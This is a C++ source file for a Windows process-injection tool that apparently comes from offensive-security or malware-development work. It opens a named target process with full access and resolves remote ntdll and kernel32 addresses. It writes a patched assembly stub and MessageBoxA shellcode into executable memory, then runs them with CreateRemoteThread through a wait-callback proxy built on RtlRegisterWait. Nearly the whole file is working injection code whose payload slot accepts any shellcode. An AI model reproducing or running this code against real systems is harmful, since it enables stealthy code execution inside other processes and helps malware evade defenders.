// mechanims flips from one local single step to two-stage corss process setup
// TODO !!
/*
1ST
	event must belong to the target process
	and callback must be executable inside target process as well
	registration needs to happen inside the target process

2ND
	create event + write shellcode to executable memory
	and trigger event

	ASLR - resolve NTDLL for the remote process, not using
	our own function pointer 

3RD
	use one executing primtive to only run the stub
*/

#include <iostream>
#include <Windows.h>
#include <winternl.h>
#include <TlHelp32.h>
#include <Psapi.h>
#include <wchar.h>


/*
& "C:\Program Files\Microsoft Visual Studio\18\Community\VC\Tools\MSVC\14.52.37025\bin\Hostx64\x64\ml64.exe" /c /nologo /Fo stub.obj TP_RemoteWaitProxyInjection.asm
& "C:\Program Files\Microsoft Visual Studio\18\Community\VC\Tools\MSVC\14.52.37025\bin\Hostx64\x64\dumpbin.exe" /disasm stub.obj > disasm.txt
*/
unsigned char asm_Stub[] = {
	0x53, 0x41, 0x54, 0x41, 0x55, 0x48, 0x83, 0xEC, 0x50, 0x33, 0xC9, 0x33,
	0xD2, 0x45, 0x33, 0xC0, 0x45, 0x33, 0xC9, 0x48, 0xB8, 0x11, 0x11, 0x11,
	0x11, 0x11, 0x11, 0x11, 0x11, 0xFF, 0xD0, 0x48, 0x8B, 0xD8, 0x48, 0xC7,
	0x44, 0x24, 0x30, 0x00, 0x00, 0x00, 0x00, 0x48, 0x8D, 0x4C, 0x24, 0x30,
	0x48, 0x8B, 0xD3, 0x4C, 0x8D, 0x05, 0x00, 0x00, 0x00, 0x00, 0x45, 0x33,
	0xC9, 0x48, 0xC7, 0x44, 0x24, 0x20, 0xFF, 0xFF, 0xFF, 0xFF, 0x48, 0xC7,
	0x44, 0x24, 0x28, 0x08, 0x00, 0x00, 0x00, 0x48, 0xB8, 0x22, 0x22, 0x22,
	0x22, 0x22, 0x22, 0x22, 0x22, 0xFF, 0xD0, 0x4C, 0x8B, 0x64, 0x24, 0x30,
	0x48, 0x8B, 0xCB, 0x48, 0xB8, 0x33, 0x33, 0x33, 0x33, 0x33, 0x33, 0x33,
	0x33, 0xFF, 0xD0, 0x49, 0x8B, 0xCC, 0x48, 0xC7, 0xC2, 0xFF, 0xFF, 0xFF,
	0xFF, 0x48, 0xB8, 0x44, 0x44, 0x44, 0x44, 0x44, 0x44, 0x44, 0x44, 0xFF,
	0xD0, 0x48, 0x83, 0xC4, 0x50, 0x41, 0x5D, 0x41, 0x5C, 0x5B, 0xC3, 0x53,
	0x48, 0x83, 0xEC, 0x20, 0x48, 0xB8, 0x55, 0x55, 0x55, 0x55, 0x55, 0x55,
	0x55, 0x55, 0xFF, 0xD0, 0x48, 0x83, 0xC4, 0x20, 0x5B, 0xC3
};
// messgaboxA shellcode
unsigned char buf[] = {
	0xfc, 0x48, 0x81, 0xe4, 0xf0, 0xff, 0xff, 0xff, 0xe8, 0xcc, 0x00, 0x00, 0x00, 0x41,
	0x51, 0x41, 0x50, 0x52, 0x51, 0x48, 0x31, 0xd2, 0x56, 0x65, 0x48, 0x8b, 0x52, 0x60,
	0x48, 0x8b, 0x52, 0x18, 0x48, 0x8b, 0x52, 0x20, 0x48, 0x0f, 0xb7, 0x4a, 0x48, 0x41,
	0xb9, 0xff, 0xd1, 0xba, 0x0c, 0x48, 0x8b, 0x72, 0x50, 0x48, 0x31, 0xc0, 0xac, 0x3c,
	0x61, 0x7c, 0x02, 0x2c, 0x20, 0x41, 0xc1, 0xc9, 0x0d, 0x41, 0x01, 0xc1, 0xe2, 0xed,
	0x52, 0x41, 0x51, 0x48, 0x8b, 0x52, 0x20, 0x8b, 0x42, 0x3c, 0x48, 0x01, 0xd0, 0x66,
	0x81, 0x78, 0x18, 0x0b, 0x02, 0x0f, 0x85, 0x6f, 0x00, 0x00, 0x00, 0x8b, 0x80, 0x88,
	0x00, 0x00, 0x00, 0x48, 0x85, 0xc0, 0x74, 0x64, 0x48, 0x01, 0xd0, 0x50, 0x8b, 0x48,
	0x18, 0x44, 0x8b, 0x40, 0x20, 0x49, 0x01, 0xd0, 0xe3, 0x53, 0x44, 0x8b, 0x4c, 0x24,
	0x08, 0x48, 0xff, 0xc9, 0x41, 0x8b, 0x34, 0x88, 0x48, 0x01, 0xd6, 0x48, 0x31, 0xc0,
	0x41, 0xc1, 0xc9, 0x0d, 0xac, 0x41, 0x01, 0xc1, 0x38, 0xe0, 0x75, 0xf1, 0x45, 0x39,
	0xd1, 0x75, 0xdb, 0x58, 0x44, 0x8b, 0x40, 0x24, 0x49, 0x01, 0xd0, 0x66, 0x41, 0x8b,
	0x0c, 0x48, 0x44, 0x8b, 0x40, 0x1c, 0x49, 0x01, 0xd0, 0x41, 0x8b, 0x04, 0x88, 0x41,
	0x58, 0x41, 0x58, 0x5e, 0x48, 0x01, 0xd0, 0x59, 0x5a, 0x41, 0x58, 0x41, 0x59, 0x41,
	0x5a, 0x48, 0x83, 0xec, 0x20, 0x41, 0x52, 0xff, 0xe0, 0x58, 0x41, 0x59, 0x5a, 0x48,
	0x8b, 0x12, 0xe9, 0x4b, 0xff, 0xff, 0xff, 0x5d, 0xe8, 0x0b, 0x00, 0x00, 0x00, 0x75,
	0x73, 0x65, 0x72, 0x33, 0x32, 0x2e, 0x64, 0x6c, 0x6c, 0x00, 0x59, 0x41, 0xba, 0xd0,
	0xee, 0x89, 0x28, 0xff, 0xd5, 0x49, 0xc7, 0xc1, 0x00, 0x00, 0x00, 0x00, 0xe8, 0x1e,
	0x00, 0x00, 0x00, 0x61, 0x72, 0x65, 0x20, 0x79, 0x6f, 0x75, 0x20, 0x72, 0x65, 0x61,
	0x64, 0x79, 0x20, 0x74, 0x6f, 0x20, 0x62, 0x65, 0x20, 0x75, 0x6e, 0x70, 0x6c, 0x75,
	0x67, 0x67, 0x65, 0x64, 0x00, 0x5a, 0xe8, 0x0b, 0x00, 0x00, 0x00, 0x4d, 0x65, 0x73,
	0x73, 0x61, 0x67, 0x65, 0x42, 0x6f, 0x78, 0x00, 0x41, 0x58, 0x48, 0x31, 0xc9, 0x41,
	0xba, 0xa2, 0xdc, 0x84, 0x5e, 0xff, 0xd5, 0xbb, 0x3f, 0x51, 0x4b, 0xee, 0x41, 0xba,
	0x05, 0xc9, 0xde, 0x81, 0xff, 0xd5, 0x48, 0x83, 0xc4, 0x28, 0x3c, 0x06, 0x7c, 0x0a,
	0x80, 0xfb, 0xe0, 0x75, 0x05, 0xbb, 0x5d, 0x2b, 0x47, 0xf5, 0x6a, 0x00, 0x59, 0x41,
	0x89, 0xda, 0xff, 0xd5
};


BOOL EnumProcess(wchar_t* lpProcessName, HANDLE* hProcess) {

	HANDLE hSnapShot = NULL;
	PROCESSENTRY32W ProcEntry = { 0 };
	ProcEntry.dwSize = sizeof(PROCESSENTRY32W);
	hSnapShot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);

	if (hSnapShot == INVALID_HANDLE_VALUE) {
		printf("[!] CreateToolhelp32Snapshot failed \n");
		CloseHandle(hSnapShot);
		return FALSE;
	}

	if (Process32FirstW(hSnapShot, &ProcEntry)) {

		do {
			if (_wcsicmp(ProcEntry.szExeFile, lpProcessName) == 0) {
				*hProcess = OpenProcess(PROCESS_ALL_ACCESS, FALSE ,ProcEntry.th32ProcessID);
				if (*hProcess != NULL) {
					CloseHandle(hSnapShot);
					return TRUE;
				}
				else {
					printf("[!] OpenProcess failed with error %lu \n", GetLastError()); 
					CloseHandle(hSnapShot); 
					return FALSE;
				}
			}
		} while (Process32NextW(hSnapShot, &ProcEntry) == TRUE);
	}

	printf("[!] Process %ls not found \n", lpProcessName);
	CloseHandle(hSnapShot);
	return FALSE;
}

// helper for offset for 3333333333333333h
int findpattern(const unsigned char* data, size_t DataSize, unsigned char byteval) {

	for (size_t x = 0; x + 8 <= DataSize; x++) {
		bool match = true;
		for (int i = 0; i < 8; i++) 
			if (data[x + i] != byteval) { 
				match = false; 
				break; 
			}
		if (match) return (int)x;
	}
	return -1;
}


//test matching but modole base
uint64_t GetModuleBase(HANDLE hProc, const wchar_t* lpModuleName) {

	DWORD pid = GetProcessId(hProc);
	if (pid == 0) {
		printf("[!] GetProcessId failed: %lu\n", GetLastError());
		return 0;
	}

	MODULEENTRY32W ModeEntry = { 0 };
	ModeEntry.dwSize = sizeof(MODULEENTRY32W);
	
	HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPMODULE  | TH32CS_SNAPMODULE32, 0);
	if (hSnapshot == INVALID_HANDLE_VALUE) {
		printf("[!] CreateToolhelp32Snapshot failed \n");
		CloseHandle(hSnapshot);
		return 0;
	}
	uint64_t base = 0;
	if (Module32FirstW(hSnapshot, &ModeEntry)) {
		do {
			if (_wcsicmp(ModeEntry.szModule, lpModuleName) == 0) {
				base = (uint64_t)ModeEntry.modBaseAddr;
				break;
			}
		} while (Module32NextW(hSnapshot, &ModeEntry) == TRUE);
	}
	CloseHandle(hSnapshot);
	return base;
}


// enumerate the target process module - different baseaddress
uint64_t GetNtdllBase(HANDLE hProc, const wchar_t* lpModuleName) {

	HMODULE lpModule[1024];
	DWORD cbNeeded;
	uint64_t ntdllBase = 0;

	if (EnumProcessModulesEx(hProc, lpModule, sizeof(lpModule), &cbNeeded, LIST_MODULES_ALL)) {
		// full lpModule / size of the single HMODULE to get the correct size
		for (unsigned int i = 0; i < (cbNeeded / sizeof(HMODULE)); i++) {
			wchar_t TaretModule[MAX_PATH];
			if (GetModuleFileNameExW(hProc, lpModule[i], TaretModule, sizeof(TaretModule) / sizeof(wchar_t))) {
				if (wcsstr(TaretModule, lpModuleName)) { 
					ntdllBase = (uint64_t)lpModule[i]; 
					break;
				}
			}
		}
	}
	else { printf("[!] EnumProcessModulesEx failed. Error: %lu\n", GetLastError()); }
	return ntdllBase;
}


BOOL TO_RemoteWaitProxyInjection(_In_ HANDLE hProcess) {

	printf("[#] Resolving remote api calls \n");
	HMODULE LocalhNtdll = GetModuleHandleW(L"ntdll.dll");	
	HMODULE LocalKernel32 = GetModuleHandleW(L"kernel32.dll");
	uint64_t remotekernel32 = GetModuleBase(hProcess, L"kernel32.dll");
	uint64_t remotentdll = GetModuleBase(hProcess, L"ntdll.dll");

	uint64_t createeventw_offset = (uint64_t)GetProcAddress(LocalKernel32, "CreateEventW") - (uint64_t)LocalKernel32;
	uint64_t setevent_offset = (uint64_t)GetProcAddress(LocalKernel32, "SetEvent") - (uint64_t)LocalKernel32;
	uint64_t rtlregisterwait = (uint64_t)GetProcAddress(LocalhNtdll, "RtlRegisterWait") - (uint64_t)LocalhNtdll;
	uint64_t rtlderegwaitex = (uint64_t)GetProcAddress(LocalhNtdll, "RtlDeregisterWaitEx") - (uint64_t)LocalhNtdll;

	uint64_t remote_rtlregisterwait_offset = remotentdll + rtlregisterwait;
	uint64_t remote_rtlderegisterwaite_offset = remotentdll + rtlderegwaitex;
	uint64_t remote_createeventw_offset = remotekernel32 + createeventw_offset;
	uint64_t remote_setevent_offset = remotekernel32 + setevent_offset;

	printf("[+]\t remote process kernel32.dll base is 0x%llX \n", remotekernel32);
	printf("[+]\t remote process ntdll.dll base is 0x%llX \n", remotentdll);
	printf("[+]\t remote process CreateEventW API offet is %llu \n", createeventw_offset);
	printf("[+]\t remote process SetEvent API offset is %llu \n", setevent_offset);
	printf("[+]\t remote process RtlRegisterWait API offset is %llu \n", remote_rtlregisterwait_offset);
	printf("[+]\t remote process RtlDeregisterWaitEx API offset is %llu \n", remote_rtlderegisterwaite_offset);

	// find pattern for each 
	int offset_cew = findpattern(asm_Stub, sizeof(asm_Stub), 0x11);
	int offset_rtlre = findpattern(asm_Stub, sizeof(asm_Stub), 0x22);
	int offset_se = findpattern(asm_Stub, sizeof(asm_Stub), 0x33);
	int offset_rtldegex = findpattern(asm_Stub, sizeof(asm_Stub), 0x44);
	int offset_shellcode = findpattern(asm_Stub, sizeof(asm_Stub), 0x55);

	if (offset_cew < 0 || offset_rtlre < 0 || offset_se < 0 || offset_rtldegex < 0 || offset_shellcode < 0) {
		printf("[!] Pattern not found!\n");
		return FALSE;
	}

	LPVOID pRemoteShellcodeAddress = VirtualAllocEx(hProcess, NULL, sizeof(buf), MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
	if (!pRemoteShellcodeAddress) { 
		printf("[!] MessageBox SC allocation failed \n"); 
		return FALSE; 
	}

	memcpy(asm_Stub + offset_cew, &remote_createeventw_offset, 8);
	memcpy(asm_Stub + offset_rtlre, &remote_rtlregisterwait_offset, 8);
	memcpy(asm_Stub + offset_se, &remote_setevent_offset, 8);
	memcpy(asm_Stub + offset_rtldegex, &remote_rtlderegisterwaite_offset, 8);
	memcpy(asm_Stub + offset_shellcode, &pRemoteShellcodeAddress, 8);

	int32_t rel = 0x55; // internal lea r8, MyCallback fix (blob-relative)
	memcpy(asm_Stub + 0x36, &rel, 4);

	// write process memory and allocate
	if (!WriteProcessMemory(hProcess, pRemoteShellcodeAddress, buf, sizeof(buf), NULL)) {
		printf("[!] WriteProcessMemory for MessageBoxA SC failed with error [ %lu ]\n", GetLastError());
		return FALSE;
	}
	LPVOID pRemoteStubExecution = VirtualAllocEx(hProcess, NULL, sizeof(asm_Stub), MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
	if (!pRemoteStubExecution) { 
		printf("[!] Stub SC allocation failed \n"); 
		return FALSE; 
	}

	if (!WriteProcessMemory(hProcess, pRemoteStubExecution, asm_Stub, sizeof(asm_Stub), NULL)) {
		printf("[!] WriteProcessMemory for Stub SC failed with error [ %lu ]\n", GetLastError());
		return FALSE;
	}

	printf("[+] Successfully allocated memory \n");
	printf("[+] Remote messagebox Shellcode address at [ 0x%p ] \n", pRemoteShellcodeAddress);
	printf("[+] Remote Stub Shellcode address at [ 0x%p ] \n", pRemoteStubExecution);
	printf("[#] Press <Enter> to run thread ...");
	(void)getchar();

	HANDLE hThread = CreateRemoteThread(hProcess, NULL, 0, (LPTHREAD_START_ROUTINE)pRemoteStubExecution, NULL, 0, NULL);
	if (hThread == NULL) {
		printf("[!] CreateRemoteThread failed with error [ %lu ] \n", GetLastError());
		return FALSE;
	}

	WaitForSingleObject(hThread, INFINITE);
	return TRUE;

}

int wmain(int argc, wchar_t *argv[]) {

	if (argc != 2) {
		printf("[!] Usage:  .\\TP_RemoteWaitProxyInjection.exe <process.exe> \n");
		return 1;
	}

	HANDLE hProcess = NULL;
	wprintf(L"[#] Searching for process %ls \n", argv[1]);

	if (!EnumProcess(argv[1], &hProcess)) {
		printf("[!] Could not enumerate your target process \n");
		return 1;
	}
	wprintf(L"[+] Target Process [ %ls ] found with ID [ %d ] \n", argv[1], GetProcessId(hProcess));
	printf("[#] Starting Remote Wait proxy injection tech \n");
	if (!TO_RemoteWaitProxyInjection(hProcess)) {
		printf("[!] TO_RemoteWaitProxyInjection failed with error [ %lu ] \n", GetLastError());
		return 1;
	}

	printf("[+] DONE!! \n");

	return 0;
}